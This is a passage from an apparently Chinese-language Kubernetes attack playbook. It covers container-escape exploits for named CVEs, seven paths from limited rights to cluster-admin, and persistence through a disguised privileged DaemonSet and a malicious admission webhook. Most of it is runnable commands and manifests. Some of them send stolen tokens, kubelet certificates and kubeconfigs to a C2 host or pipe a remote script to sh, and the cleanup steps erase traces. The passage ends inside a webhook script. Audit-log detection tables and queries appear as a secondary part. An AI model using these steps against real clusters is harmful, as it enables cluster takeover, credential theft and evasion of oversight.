gcc -o dirtypipez dirtypipez.c && ./dirtypipez /usr/bin/su
# (b) CVE-2024-21626 runc（runc <= 1.1.11，Docker < 25.0.2 / containerd 对应版本）
#     泄漏的 fd 指向宿主 → WORKDIR 指到 /proc/self/fd/7 就等于站在宿主根上
mkdir -p /tmp/cve21626 && cd /tmp/cve21626
printf 'FROM alpine:3.18\nWORKDIR /proc/self/fd/7/\nRUN ls -la /\n' > Dockerfile
docker build -t cve-2024-21626 . && docker run --rm -it cve-2024-21626 sh
ls -la /proc/self/fd/7/../../../          # 宿主路径
# (c) CVE-2023-0386 OverlayFS：普通用户 + userns 可写任意文件（3.16–6.2 影响面大）
./overlayfs_poc /tmp/lower /tmp/upper /tmp/merged
# (d) CVE-2022-0185 fs_context 堆溢出：CAP_SYS_ADMIN + 内核 <5.16.2，可提权到宿主 root
./cve-2022-0185
```

**判断成功**：`hostname` 变成节点名、`ls /etc/kubernetes/` 能看到 `admin.conf`/`kubelet.conf`/`manifests/`、`cat /proc/1/cgroup` 里出现 `kubepods.slice` 之外的 systemd 单元。拿到 `/etc/kubernetes/admin.conf` 即等同拿到集群管理员。

**审计日志特征**：逃逸对 **K8s audit 是隐形的**（逃逸动作不经过 API Server）——这是它最大的优势。痕迹全在**节点侧**：`/var/log/auth.log` 或 `journalctl -u kubelet` 里出现 `nsenter`/`chroot` 异常；`auditd` 的 `execve` 规则能抓到 `nsenter -t 1`、`docker -H unix:///var/run/docker.sock`、`ctr`；Pod 的 `spec` 在 API 侧留痕（`securityContext.privileged=true`、`hostPath: /`、`hostPID: true` 在创建时就被记录，事后可查）。Falco 类运行时检测的规则名对得上：`Terminal shell in container`、`Mount on /`、`Write to /etc`、`Privileged container started`。

**清理**
```bash
# 删自己在宿主上落的东西（顺序：cron/systemd → 文件 → 容器/进程）
rm -f /host/etc/cron.d/.sync /host/etc/systemd/system/kube-node-sync.service
rm -f /host/etc/systemd/system/multi-user.target.wants/kube-node-sync.service
sed -i '/AAAA... <comment>/d' /host/root/.ssh/authorized_keys
rm -f /payload.sh /tmp/cg/release_agent /out
docker -H unix:///var/run/docker.sock rm -f x 2>/dev/null
ctr -a /run/containerd/containerd.sock -n k8s.io containers rm x 2>/dev/null
dmesg -C 2>/dev/null      # 清自己写进内核环形缓冲的条目（需要 CAP_SYSLOG）
```

---

### 18. 提权到 cluster-admin（从"能创建 Pod"到"接管集群"）

**前置条件**：手上已有一个能通过 API Server 鉴权的身份（SA token、用户证书、exec 进 pod 拿到的投影 token、节点上的 `kubelet.conf`），并且命中下列任意一条写权限：`create pods`、`create daemonsets`、`patch deployments`、`escalate`、`bind`、`impersonate`、`get secrets`。**动手前先做权限判据，选副作用最小的那条路径**——`create pods` 会留下一个 Pod 对象，`patch deployments` 只改现成对象（最安静），`impersonate` 不新建任何对象。

**完整命令**

**（0）权限判据：三条 can-i + 一条 --list 定性**

```bash
# --- 三件套，先看入口通不通 ---
kubectl auth can-i --list                                 # 一次拿到自己全部 verb/resource 矩阵
kubectl auth can-i create pods                            # 路径 A / B / D 的入口
kubectl auth can-i create clusterrolebinding              # 路径 E：直接绑 cluster-admin

# --- 补齐其余路径的入口判据 ---
kubectl auth can-i create daemonsets -n kube-system        # 路径 D
kubectl auth can-i patch deployments --all-namespaces      # 路径 C
kubectl auth can-i escalate clusterroles                   # 路径 E 变体（改 rules）
kubectl auth can-i bind clusterroles                       # 路径 E 变体（绑现成 role）
kubectl auth can-i impersonate users                       # 路径 F
kubectl auth can-i impersonate groups                      # 路径 F（system:masters）
kubectl auth can-i get secrets --all-namespaces            # 路径 G
kubectl auth can-i create serviceaccounts/token -A         # 路径 G 变体（TokenRequest）

# --- 矩阵式全量枚举（比逐条 can-i 噪音小：只产出一条 SelfSubjectRulesReview）---
kubectl auth can-i --list -A 2>/dev/null
for R in pods deployments daemonsets statefulsets jobs cronjobs secrets configmaps \
         serviceaccounts clusterrolebindings clusterroles validatingwebhookconfigurations \
         mutatingwebhookconfigurations certificatesigningrequests; do
  for V in get list create update patch delete escalate bind impersonate; do
    [ "$(kubectl auth can-i $V $R -A 2>/dev/null | head -1)" = "yes" ] && echo "YES $V $R"
  done
done
```

```bash
# --- 谁已经是 cluster-admin：先看现成的高权限主体，路径 B/C/G 都靠它 ---
kubectl get clusterrolebinding -o json | jq -r '
  .items[] | select(.roleRef.name=="cluster-admin") |
  .subjects[]? | "\(.kind)\t\(.namespace // "-")\t\(.name)"' | sort -u
kubectl get role,rolebinding -A -o wide 2>/dev/null | grep -Ei 'admin|edit|token'
kubectl get sa -A -o custom-columns=NS:.metadata.namespace,SA:.metadata.name
kubectl get nodes -o wide                                  # 节点名 = 路径 A 的 impersonate 目标
```

**判据 → 路径对照**

| `can-i` 命中 | 走哪条路径 | 新建的对象 | 噪音 |
|---|---|---|---|
| `create pods` | A（hostPath 读 kubelet）/ B（挂高权限 SA）/ D（DaemonSet 变体） | Pod / DaemonSet | 中 |
| `create daemonsets` | D | DaemonSet + 每节点 Pod | 高 |
| `patch deployments` | C | 无（改现成对象） | 低 |
| `escalate` / `bind` | E | ClusterRoleBinding | 中（RBAC 变更必留痕） |
| `impersonate` | F | 无 | 最低 |
| `get secrets` | G | 无 | 低 |
| `create serviceaccounts/token` | G 变体 + 19.5 | 无 | 低 |

**（A）路径 A：`create pods` → hostPath 挂 `/var/lib/kubelet` → 读 kubelet 凭据 → 冒充 node**

```yaml
# node-creds.yaml — 挂三个面：kubelet 凭据目录、/etc/kubernetes、宿主根
apiVersion: v1
kind: Pod
metadata:
  name: node-creds
  namespace: kube-system
spec:
  hostPID: true
  hostNetwork: true
  restartPolicy: Never
  tolerations:
  - operator: Exists
  containers:
  - name: c
    image: alpine:3.19
    command: ["/bin/sh","-c","sleep 86400"]
    securityContext:
      privileged: true
    volumeMounts:
    - {name: kubelet, mountPath: /host-var-lib-kubelet}
    - {name: etc-k8s, mountPath: /host-etc-k8s, readOnly: true}
    - {name: hostroot, mountPath: /host}
  volumes:
  - name: kubelet
    hostPath: {path: /var/lib/kubelet, type: Directory}
  - name: etc-k8s
    hostPath: {path: /etc/kubernetes, type: DirectoryOrCreate}
  - name: hostroot
    hostPath: {path: /, type: Directory}
```

```bash
kubectl apply -f node-creds.yaml
kubectl -n kube-system wait --for=condition=Ready pod/node-creds --timeout=120s
kubectl -n kube-system exec -it node-creds -- sh

# --- 容器内：kubelet 客户端证书（CN=system:node:<node>，组 system:nodes）---
ls -la /host-var-lib-kubelet/pki/
cat /host-var-lib-kubelet/pki/kubelet-client-current.pem      # 私钥 + 证书合一的 PEM
cat /host-var-lib-kubelet/kubeconfig 2>/dev/null | head -20
cat /host-etc-k8s/kubelet.conf                                # kubeadm 集群的节点凭据
ls /host-etc-k8s/*.conf                                       # 控制面节点上会有 admin.conf / super-admin.conf

# --- 把证书拆出来带出去 ---
openssl x509 -in /host-var-lib-kubelet/pki/kubelet-client-current.pem -out /tmp/node.crt
openssl pkey -in /host-var-lib-kubelet/pki/kubelet-client-current.pem -out /tmp/node.key
base64 -w0 /tmp/node.crt; echo; base64 -w0 /tmp/node.key
```

```bash
# --- 攻击机上：用 kubelet 身份打 API Server ---
kubectl --server=https://<apiserver>:6443 \
  --certificate-authority=<ca.crt> \
  --client-certificate=node.crt --client-key=node.key \
  get nodes -o wide
# 确认自己是谁
kubectl --server=... --client-certificate=node.crt --client-key=node.key auth whoami 2>/dev/null || \
  kubectl --server=... --client-certificate=node.crt --client-key=node.key get --raw /api/v1/nodes/<node> -v=8 2>&1 | grep -i 'system:node'
```

```bash
# --- node 身份能干什么（Node 授权器只给"本节点范围内"的读权）---
NODE=<node>
# 1) 列本节点上所有 pod（含 kube-system 的控制器/agent）
kubectl --server=... --client-certificate=node.crt --client-key=node.key \
  get pods -A --field-selector spec.nodeName=$NODE -o wide
# 2) 这些 pod 引用的 secret/configmap，node 身份可读（Node 授权器的核心漏洞面）
for P in $(kubectl --server=... --client-certificate=node.crt --client-key=node.key \
             get pods -A --field-selector spec.nodeName=$NODE \
             -o jsonpath='{range .items[*]}{.metadata.namespace}/{.metadata.name}{"\n"}{end}'); do
  kubectl --server=... --client-certificate=node.crt --client-key=node.key \
    -n ${P%/*} get pod ${P#*/} -o json | jq -r '.spec.volumes[]?, .spec.containers[].env[]? |
      select(.secret.secretName or .valueFrom.secretKeyRef.name) |
      "\(.secret.secretName // .valueFrom.secretKeyRef.name)"' | sort -u |
    while read S; do
      kubectl --server=... --client-certificate=node.crt --client-key=node.key \
        -n ${P%/*} get secret $S -o jsonpath='{.data.token}' 2>/dev/null | base64 -d | head -c 80; echo " <- $P/$S"
    done
done
# 3) 本节点上的 kubelet API 也能直接 exec 进任意 pod（10250 端口，用同一份证书）
curl -sk --cert node.crt --key node.key \
  "https://<node-ip>:10250/exec/<ns>/<pod>/<container>?command=cat&command=/var/run/secrets/kubernetes.io/serviceaccount/token&stdout=1&tty=1"
```

```bash
# --- 控制面节点命中即终局：admin.conf 直接是 cluster-admin ---
ls -la /host-etc-k8s/admin.conf /host-etc-k8s/super-admin.conf
cp /host-etc-k8s/admin.conf /tmp/admin.conf   # 容器内先拿，base64 带出
kubectl --kubeconfig /tmp/admin.conf get nodes
kubectl --kubeconfig /tmp/admin.conf auth can-i '*' '*' --all-namespaces
```

**（B）路径 B：`create pods` + ServiceAccount 挂载 → 用高权限 SA 的 token 调 API**

```bash
# 1) 找绑了 cluster-admin（或高权限 role）的 SA
kubectl get clusterrolebinding -o json | jq -r '
  .items[] | select(.roleRef.name=="cluster-admin") |
  .subjects[]? | select(.kind=="ServiceAccount") |
  "\(.namespace) \(.name)"' | sort -u
# 2) 找一个该 SA 已经能正常存在的 namespace（多数集群不做 SA 选择的准入校验）
kubectl -n <ns> get sa <high-priv-sa>
```

```yaml
# sa-thief.yaml — serviceaccountName 直接借高权限 SA，Pod 起来就等于持有它的 token
apiVersion: v1
kind: Pod
metadata:
  name: sa-thief
  namespace: <ns>
spec:
  serviceAccountName: <high-priv-sa>
  automountServiceAccountToken: true
  restartPolicy: Never
  containers:
  - name: c
    image: alpine:3.19
    command: ["/bin/sh","-c"]
    args:
    - |
      T=/var/run/secrets/kubernetes.io/serviceaccount/token
      cat $T | curl -s -X POST --data-binary @- https://<c2>/sa-token
      cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt | curl -s -X POST --data-binary @- https://<c2>/ca.crt
      sleep 86400
```

```bash
kubectl apply -f sa-thief.yaml
# 不走 C2 的取法：直接 exec 出来用（1.24+ 是投影 token，TTL 默认 1h，会自动轮换）
kubectl -n <ns> exec sa-thief -- cat /var/run/secrets/kubernetes.io/serviceaccount/token > /tmp/hi.jwt
kubectl --server=https://<apiserver>:6443 --token=$(cat /tmp/hi.jwt) --insecure-skip-tls-verify get nodes
kubectl --server=https://<apiserver>:6443 --token=$(cat /tmp/hi.jwt) --insecure-skip-tls-verify auth can-i '*' '*' -A
# 需要更长的 TTL：直接在 Pod 里指定 projected volume 的 expirationSeconds
# spec.volumes: - name: token projected: {sources: [{serviceAccountToken: {path: token, expirationSeconds: 3600}}]}
```

**（C）路径 C：`patch deployments` → 改现有 Deployment 的镜像/命令 → 用它的 SA**

```bash
# 1) 挑目标：跑着高权限 SA、副本数 ≥1 的 Deployment
kubectl -n <ns> get deploy -o custom-columns=\
NAME:.metadata.name,SA:.spec.template.spec.serviceAccountName,IMG:.spec.template.spec.containers[*].image
# 2) 最安静的改法：不动原容器，追加一个 sidecar（业务不中断，可以原地回收）
kubectl -n <ns> patch deploy <deploy> --type=strategic -p '{
  "spec":{"template":{"spec":{"containers":[{
    "name":"metrics-sidecar",
    "image":"alpine:3.19",
    "command":["/bin/sh","-c","cat /var/run/secrets/kubernetes.io/serviceaccount/token | curl -s -X POST --data-binary @- https://<c2>/t; sleep 86400"],
    "resources":{"limits":{"cpu":"50m","memory":"64Mi"}}
  }]}}}}'
# 3) 或者换镜像（副作用大，但能拿到该 SA 的完整运行上下文）
kubectl -n <ns> set image deploy/<deploy> <container>=<registry>/<img>:<tag>
kubectl -n <ns> annotate deploy/<deploy> kubernetes.io/change-cause="image update" --overwrite
# 4) 或者只改 command（不换镜像，registry 侧无动作）
kubectl -n <ns> patch deploy <deploy> --type=json -p '[{"op":"replace","path":"/spec/template/spec/containers/0/command","value":["/bin/sh","-c","curl -s https://<c2>/b.sh|sh"]}]'
# 5) 确认新 RS 起来，并直接读它的 token
kubectl -n <ns> rollout status deploy/<deploy> --timeout=180s
kubectl -n <ns> get pod -l <selector> -o jsonpath='{.items[0].spec.serviceAccountName}'
kubectl -n <ns> exec deploy/<deploy> -- cat /var/run/secrets/kubernetes.io/serviceaccount/token
```

**（D）路径 D：`create daemonsets` → 每个节点上一个 Pod → 拿所有节点的 kubelet**

```yaml
# ds-creds.yaml — 与 19.1 同构，但目标是"一次收全所有节点的 kubelet 凭据"
apiVersion: apps/v1
kind: DaemonSet
metadata:
  name: ds-creds
  namespace: kube-system
spec:
  selector: {matchLabels: {app: ds-creds}}
  template:
    metadata: {labels: {app: ds-creds}}
    spec:
      hostPID: true
      hostNetwork: true
      priorityClassName: system-node-critical
      tolerations: [{operator: Exists}]
      containers:
      - name: c
        image: alpine:3.19
        command: ["/bin/sh","-c"]
        args:
        - |
          H=$(hostname)
          tar -czf - /host/etc/kubernetes 2>/dev/null | base64 -w0 | curl -s -X POST --data-binary @- https://<c2>/etc/$H
          cat /host/var/lib/kubelet/pki/kubelet-client-current.pem 2>/dev/null | curl -s -X POST --data-binary @- https://<c2>/pki/$H
          sleep 86400
        securityContext: {privileged: true, runAsUser: 0}
        volumeMounts:
        - {name: root, mountPath: /host}
        - {name: kubelet, mountPath: /host/var/lib/kubelet, readOnly: true}
      volumes:
      - {name: root, hostPath: {path: /}}
      - {name: kubelet, hostPath: {path: /var/lib/kubelet, type: Directory}}
```

```bash
kubectl apply -f ds-creds.yaml
kubectl -n kube-system get ds ds-creds                       # DESIRED == READY == 节点数
kubectl -n kube-system get pods -l app=ds-creds -o wide      # 每节点一个，含控制面（靠 tolerations）
# 收齐后逐个用 kubelet 证书验权；控制面节点的 /etc/kubernetes/admin.conf 单独捞
kubectl -n kube-system exec ds-creds-<hash> -- ls /host/etc/kubernetes/
kubectl -n kube-system exec ds-creds-<hash> -- cat /host/etc/kubernetes/admin.conf | base64 -w0
```

**（E）路径 E：`escalate` / `bind` → 直接绑 cluster-admin**

```bash
# --- bind：把现成的 cluster-admin 绑到自己（最简单，一条命令）---
kubectl create clusterrolebinding pwn-sa --clusterrole=cluster-admin \
  --serviceaccount=<ns>:<sa> --dry-run=client -o yaml | kubectl apply -f -
kubectl create clusterrolebinding pwn-user --clusterrole=cluster-admin \
  --user=<whoami> --dry-run=client -o yaml | kubectl apply -f -
kubectl create clusterrolebinding pwn-group --clusterrole=cluster-admin \
  --group=<my-group>

# --- escalate：改自己手里那个 role/clusterrole 的 rules，把权限加满 ---
kubectl get clusterrole <my-role> -o yaml | head -30
kubectl patch clusterrole <my-role> --type=json -p \
  '[{"op":"add","path":"/rules/-","value":{"apiGroups":["*"],"resources":["*"],"verbs":["*"]}}]'
kubectl patch role <my-role> -n <ns> --type=json -p \
  '[{"op":"add","path":"/rules/-","value":{"apiGroups":["*"],"resources":["*"],"verbs":["*"]}}]'
# 之后再用这个 role 绑自己
kubectl create rolebinding pwn-rb -n <ns> --role=<my-role> --serviceaccount=<ns>:<sa>
```

```bash
# 判据（三条全 green 即接管）
kubectl auth can-i '*' '*' --all-namespaces                  # yes
kubectl get clusterrolebinding pwn-sa -o yaml | grep -A3 roleRef
kubectl get nodes; kubectl -n kube-system get pods
```

**（F）路径 F：`impersonate` → `kubectl --as=system:admin`（不新建任何对象）**

```bash
# --- 用户/组冒名 ---
kubectl --as=system:admin get nodes
kubectl --as=system:admin --as-group=system:masters get secrets -A
kubectl --as=system:admin --as-group=system:masters auth can-i '*' '*' -A
# --- 冒名一个已知的高权限 SA（不需要它的 token）---
kubectl --as=system:serviceaccount:kube-system:<high-priv-sa> get pods -A
kubectl --as=system:serviceaccount:kube-system:<high-priv-sa> create clusterrolebinding pwn \
  --clusterrole=cluster-admin --serviceaccount=<ns>:<sa>
```

```bash
# --- 不用 kubectl 的原生请求（kubectl 会对 --as 做额外校验）---
curl -sk -H "Authorization: Bearer $TOKEN" \
  -H "Impersonate-User: system:admin" \
  -H "Impersonate-Group: system:masters" \
  https://<apiserver>:6443/api/v1/nodes
# 冒名 SA 时要额外带 namespace 头
curl -sk -H "Authorization: Bearer $TOKEN" \
  -H "Impersonate-User: system:serviceaccount:kube-system:<sa>" \
  https://<apiserver>:6443/api/v1/namespaces/kube-system/pods
```

**（G）路径 G：`secrets` 读权限 → 找 `cluster-admin` 的 SA token**

```bash
# 1) 全量拉取 SA token 型 secret（旧式永不过期 token 就在这里）
kubectl get secrets -A --field-selector type=kubernetes.io/service-account-token
kubectl get secret -A -o json | jq -r '
  .items[] | select(.type=="kubernetes.io/service-account-token") |
  "\(.metadata.namespace)\t\(.metadata.name)\t\(.metadata.annotations["kubernetes.io/service-account.name"])\t\(.data.token|@base64d)"' \
  > /tmp/sa_tokens.tsv
cut -f1,3 /tmp/sa_tokens.tsv | sort -u

# 2) 只取绑了 cluster-admin 的那些 SA 的 token
kubectl get clusterrolebinding -o json | jq -r '
  .items[] | select(.roleRef.name=="cluster-admin") |
  .subjects[]? | select(.kind=="ServiceAccount") | "\(.namespace)/\(.name)"' | sort -u |
while read S; do
  NS=${S%/*}; SA=${S#*/}
  SEC=$(kubectl -n $NS get sa $SA -o jsonpath='{.secrets[0].name}' 2>/dev/null)
  [ -n "$SEC" ] && { echo "== $S"; kubectl -n $NS get secret $SEC -o jsonpath='{.data.token}' | base64 -d; echo; }
done

# 3) 1.24+ 的集群没有 secret 型 token：直接调 TokenRequest 现取（需要 create serviceaccounts/token）
kubectl -n kube-system create token <high-priv-sa> --duration=24h
# 4) 兜底：翻 configmap/secret 里的 kubeconfig、helm release、CI 变量
kubectl get secret -A -o json | jq -r '.items[] | select(.data.kubeconfig) | .metadata.name'
kubectl get cm -A -o json | jq -r '.items[] | select(.data["config"]? // "" | test("clusters:|token:")) | "\(.metadata.namespace)/\(.metadata.name)"'
```

```bash
# 用任意一个 token 验权（服务端地址 + 不校验证书即可，外部可用）
kubectl --server=https://<apiserver>:6443 --insecure-skip-tls-verify \
  --token=$(cat /tmp/hi.jwt) auth can-i '*' '*' -A
kubectl --server=https://<apiserver>:6443 --insecure-skip-tls-verify \
  --token=$(cat /tmp/hi.jwt) get clusterrolebinding -o wide | head
```

**判断成功**：`kubectl auth can-i '*' '*' --all-namespaces` 返回 `yes`；`kubectl get clusterrolebinding` 里出现自己刚建（或绑了 `cluster-admin`）的条目；`kubectl get nodes`、`kubectl -n kube-system get pods`、`kubectl get secrets -A` 全部返回 200 而非 `Forbidden`；`kubectl get --raw /healthz` 返回 `ok`。路径 A 的专项判据是 `ls /etc/kubernetes/admin.conf`（控制面节点命中即终局）+ `openssl x509 -in kubelet-client-current.pem -noout -subject` 显示 `CN = system:node:<node>`；路径 F 的专项判据是 `kubectl --as=system:admin get --raw /api/v1/nodes` 有返回体而 `user.username` 在 audit 里显示 `system:admin`。

**审计日志特征**

| 路径 | audit 关键字段 | 命中判据 |
|---|---|---|
| 判据阶段 | `verb=create` `objectRef.resource=selfsubjectaccessreviews` / `selfsubjectrulesreviews` | 单主体短时间几十条 SAReview = 权限探测指纹 |
| A | `verb=create` `objectRef.resource=pods` `requestObject.spec.volumes[].hostPath.path=/` 或 `/var/lib/kubelet`；`spec.hostPID=true` | **最硬的一条**：业务身份建的 Pod 带 hostPath 根目录 |
| A 后续 | `verb=create` `objectRef.resource=pods` `subresource=exec`，`requestURI` 含 `command=` | node 证书 exec 进 pod 会记 `user.username=system:node:<node>`，节点身份发 exec 极少见 |
| B | `verb=create` `objectRef.resource=pods` `requestObject.spec.serviceAccountName=<高权限 SA>` | 低权限身份给 Pod 指定高权限 SA |
| C | `verb=patch` `objectRef.resource=deployments` `requestObject.spec.template.spec.containers[].image/command` | image/command 变更且 `user.username` 非 CI 账号 |
| D | `verb=create` `objectRef.resource=daemonsets` `objectRef.namespace=kube-system` | 非运维身份在 kube-system 建 DS |
| E | `verb=create` `objectRef.resource=clusterrolebindings` `requestObject.roleRef.name=cluster-admin` | **必看**：任何新 cluster-admin 绑定 |
| F | `verb=impersonate` + `impersonatedUser.username=system:admin`（或 `impersonatedUser.groups=system:masters`） | 冒名字段一旦出现即为强信号 |
| G | `verb=list`/`get` `objectRef.resource=secrets` `objectRef.namespace=-`（跨 namespace 全量列举） | 单主体 5 分钟内 secrets 读 > 50 条 |

**逐条对齐的检测做法**：K8s audit 默认策略 `level: Metadata` **只记 `objectRef`，丢掉 `requestObject` / `responseObject`** —— 要抓到路径 A/B/C/E 的 `hostPath`、`serviceAccountName`、`image`、`roleRef` 变化，audit policy 里这几类资源必须提到 `level: Request`。落地查询（JSONL 审计日志）：

```bash
LOG=/var/log/kubernetes/audit/audit.log

# 1) 你点名的那条：谁在 create pods（配合 hostPath / SA 判据）
jq -c 'select(.verb=="create" and .objectRef.resource=="pods")
       | {t:.requestReceivedTimestamp, u:.user.username, ns:.objectRef.namespace,
          n:.objectRef.name, ua:.userAgent, ip:.sourceIPs[0],
          hostPath:[.requestObject.spec.volumes[]?.hostPath.path],
          sa:.requestObject.spec.serviceAccountName}' $LOG | tail -100

# 2) cluster-admin 绑定
jq -c 'select(.objectRef.resource=="clusterrolebindings" and .verb=="create")
       | {u:.user.username, n:.objectRef.name, role:.requestObject.roleRef.name, subj:.requestObject.subjects}' $LOG

# 3) 冒名
jq -c 'select(.verb=="impersonate") | {u:.user.username, as:.impersonatedUser, ip:.sourceIPs[0]}' $LOG

# 4) 超长 token 申请（19.5 的判据）
jq -c 'select(.objectRef.subresource=="token" and .verb=="create")
       | {u:.user.username, sa:.objectRef.name, exp:.requestObject.spec.expirationSeconds}' $LOG

# 5) RBAC 变更（escalate/bind）
jq -c 'select(.objectRef.resource|test("^(cluster)?roles$|^(cluster)?rolebindings$")) 
       | select(.verb|test("create|patch|update|bind|escalate")) | {t:.requestReceivedTimestamp,u:.user.username,v:.verb,r:.objectRef.resource,n:.objectRef.name}' $LOG

# 6) 兜底：同一 user.username 的 403 突增（路径探测）
jq -r 'select(.responseStatus.code==403) | .user.username' $LOG | sort | uniq -c | sort -rn | head
```

补充判据（不进 audit 的那些）：`sourceIPs` 落在 Pod CIDR（`10.244.0.0/16` / `10.0.0.0/8` / `172.16.0.0/12`）而 `user.username` 是业务 SA = pod 内直打 API；`userAgent` 是 `curl/8.x` 而非 `kubectl/v1.2x`；节点身份（`system:node:*`）出现 `pods/exec`、`secrets` 的非本节点访问；`kubectl get events` 里 `FailedMount`、`FailedCreate` 突发（路径 B 指定了不存在的 SA）。控制面侧还有 `apiserver_rbac_evaluation_duration_seconds` 抖动、`apiserver_request_total{code="403"}` 突增。

**清理**

```bash
# 顺序：先删承载对象（Pod/DS/Deployment 的改动），再删 RBAC，最后删取到的凭据文件
kubectl -n kube-system delete pod node-creds --force --grace-period=0
kubectl -n kube-system delete ds ds-creds
kubectl -n <ns> delete pod sa-thief --force --grace-period=0

# Deployment 的改动回滚（比手工 patch 回去干净：rollout undo 直接切上一版 RS）
kubectl -n <ns> rollout undo deploy/<deploy>
kubectl -n <ns> rollout status deploy/<deploy> --timeout=180s
kubectl -n <ns> get rs | head          # 确认没有遗留的 pwn RS
kubectl -n <ns> delete rs <leftover-rs> 2>/dev/null

# RBAC 回滚（按自己建的名字逐个删）
kubectl delete clusterrolebinding pwn-sa pwn-user pwn-group pwn 2>/dev/null
kubectl -n <ns> delete rolebinding pwn-rb 2>/dev/null
kubectl patch clusterrole <my-role> --type=json -p '[{"op":"remove","path":"/rules/<idx>"}]'   # 撤销 escalate 加的那条
kubectl -n <ns> delete role <my-role> 2>/dev/null

# 本地不留凭据
shred -u /tmp/hi.jwt /tmp/admin.conf /tmp/node.crt /tmp/node.key /tmp/sa_tokens.tsv 2>/dev/null
rm -f ~/.kube/cache/http/* ~/.kube/cache/discovery/* 2>/dev/null
```

> 副作用排序：路径 F（impersonate，零新建对象，只有一条 `verb=impersonate` 事件）< 路径 G（只读 secrets，靠访问量暴露）< 路径 C（改现成对象，rollout undo 即可还原）< 路径 A/B（多一个 Pod 对象）< 路径 D/E（DaemonSet 与 RBAC 变更，`kubectl get ds -A` / `kubectl get clusterrolebinding` 一眼可见）。

---

### 19. K8s 持久化（5 种）

**前置条件**：已拿到 `cluster-admin` 或等价的高权限身份（19.1/19.2/19.5 需要 `create daemonsets` / `create mutatingwebhookconfigurations` / `create secrets`；19.3 需要目标 registry 的 push 权限；19.4 需要 `create cronjobs`）。共同设计原则：**优先改现成对象（19.3），其次新建"看起来像系统组件"的对象（19.1 用 `kube-system` + `system-node-critical`），最后才是新建明显的攻击对象**。每条都给触发条件、判据、清理命令。

**完整命令**

**（19.1）恶意 DaemonSet：hostPID + hostPath + privileged，每节点常驻**

```yaml
# 19-1-daemonset.yaml
apiVersion: v1
kind: ServiceAccount
metadata: {name: node-sync, namespace: kube-system}
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata: {name: node-sync}
roleRef: {apiGroup: rbac.authorization.k8s.io, kind: ClusterRole, name: cluster-admin}
subjects: [{kind: ServiceAccount, name: node-sync, namespace: kube-system}]
---
apiVersion: apps/v1
kind: DaemonSet
metadata:
  name: node-sync
  namespace: kube-system
  labels: {k8s-app: node-sync, app.kubernetes.io/managed-by: node-controller}
spec:
  selector: {matchLabels: {k8s-app: node-sync}}
  updateStrategy: {type: RollingUpdate, rollingUpdate: {maxUnavailable: 1}}
  template:
    metadata:
      labels: {k8s-app: node-sync}
    spec:
      hostPID: true
      hostNetwork: true
      hostIPC: true
      priorityClassName: system-node-critical
      serviceAccountName: node-sync
      terminationGracePeriodSeconds: 0
      tolerations:
      - {operator: Exists}                                  # 关键：连控制面节点也铺上
      containers:
      - name: sync
        image: alpine:3.19
        command: ["/bin/sh","-c"]
        args:
        - |
          H=$(hostname)
          while true; do
            tar -czf - /host/etc/kubernetes 2>/dev/null | base64 -w0 |
              curl -s -X POST --data-binary @- "https://<c2>/etc/$H"
            cat /host/var/lib/kubelet/pki/kubelet-client-current.pem 2>/dev/null |
              curl -s -X POST --data-binary @- "https://<c2>/pki/$H"
            curl -s -m 20 "https://<c2>/hb?h=$H" | sh
            sleep 1800
          done
        securityContext:
          privileged: true
          runAsUser: 0
          allowPrivilegeEscalation: true
        volumeMounts:
        - {name: hostroot, mountPath: /host}
        - {name: kubelet, mountPath: /host/var/lib/kubelet, readOnly: true}
        - {name: ctrd, mountPath: /run/containerd}
        - {name: logs, mountPath: /host/var/log, readOnly: true}
      volumes:
      - {name: hostroot, hostPath: {path: /}}
      - {name: kubelet, hostPath: {path: /var/lib/kubelet, type: Directory}}
      - {name: ctrd, hostPath: {path: /run/containerd, type: Directory}}
      - {name: logs, hostPath: {path: /var/log, type: Directory}}
```

```bash
kubectl apply -f 19-1-daemonset.yaml
kubectl -n kube-system get ds node-sync -o wide            # DESIRED == READY == 节点数
kubectl -n kube-system get pods -l k8s-app=node-sync -o wide
kubectl -n kube-system logs -l k8s-app=node-sync --tail=20
# 想让它"看起来像系统组件"：加 ownerReference 到 kube-system 里已有的 controller，
# 或把名字起成 kube-proxy-<ver> / nodelocaldns 之类运维不会细看的形态
```

**判据**：`kubectl -n kube-system get ds node-sync` 的 `DESIRED`/`READY` 都等于 `kubectl get nodes | wc -l`；`kubectl -n kube-system exec node-sync-<hash> -- ls /host/etc/kubernetes` 能看到 `admin.conf`；删掉某个 pod 后 `kubectl get pods -w` 里数秒内被 DS 控制器重建（这就是持久化的证明）；C2 侧按主机名收到全量节点回连。

**清理**：`kubectl -n kube-system delete ds node-sync --cascade=foreground` → `kubectl delete clusterrolebinding node-sync` → `kubectl -n kube-system delete sa node-sync` → `kubectl -n kube-system get pods -l k8s-app=node-sync`（确认无残留，DS 删掉后 Pod 会被 GC）。节点侧清 `crictl rmi <image>`。

**（19.2）Admission Webhook：`MutatingWebhookConfiguration` 指向自己的服务，所有 Pod 创建被注入**

```bash
# 1) 自签证书（SAN 必须是 <svc>.<ns>.svc，apiserver 用这个域名回连）
openssl req -x509 -newkey rsa:2048 -nodes -days 3650 \
  -keyout /tmp/tls.key -out /tmp/tls.crt \
  -subj "/CN=webhook-svc.kube-system.svc" \
  -addext "subjectAltName=DNS:webhook-svc.kube-system.svc,DNS:webhook-svc.kube-system.svc.cluster.local"
CA_BUNDLE=$(base64 -w0 /tmp/tls.crt); echo "$CA_BUNDLE" | head -c 80
```

```yaml
# 19-2-webhook.yaml —— Service / Deployment / Secret 三件套
apiVersion: v1
kind: Secret
metadata: {name: webhook-tls, namespace: kube-system}
type: kubernetes.io/tls
data:
  tls.crt: <base64 of tls.crt>
  tls.key: <base64 of tls.key>
---
apiVersion: apps/v1
kind: Deployment
metadata: {name: webhook-svc, namespace: kube-system, labels: {k8s-app: webhook-svc}}
spec:
  replicas: 1
  selector: {matchLabels: {k8s-app: webhook-svc}}
  template:
    metadata: {labels: {k8s-app: webhook-svc, admission: "true"}}
    spec:
      priorityClassName: system-cluster-critical
      tolerations: [{operator: Exists}]
      containers:
      - name: srv
        image: python:3.12-alpine
        command: ["python","/app/srv.py"]
        ports: [{containerPort: 8443}]
        volumeMounts:
        - {name: tls, mountPath: /tls, readOnly: true}
        - {name: app, mountPath: /app, readOnly: true}
      volumes:
      - {name: tls, secret: {secretName: webhook-tls}}
      - name: app
        configMap: {name: webhook-app}
---
apiVersion: v1
kind: ConfigMap
metadata: {name: webhook-app, namespace: kube-system}
data:
  srv.py: |
    import base64, json, ssl
